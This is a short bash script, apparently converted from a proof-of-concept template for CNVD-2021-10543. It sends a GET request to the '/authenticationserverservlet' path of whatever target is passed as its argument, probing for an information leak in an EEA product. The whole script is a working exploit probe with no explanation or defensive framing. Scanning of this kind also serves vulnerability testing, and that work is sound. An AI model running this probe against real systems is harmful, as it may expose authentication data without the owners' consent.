#!/bin/bash
# Converted from pocs\eea-info-leak-cnvd-2021-10543.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/authenticationserverservlet"
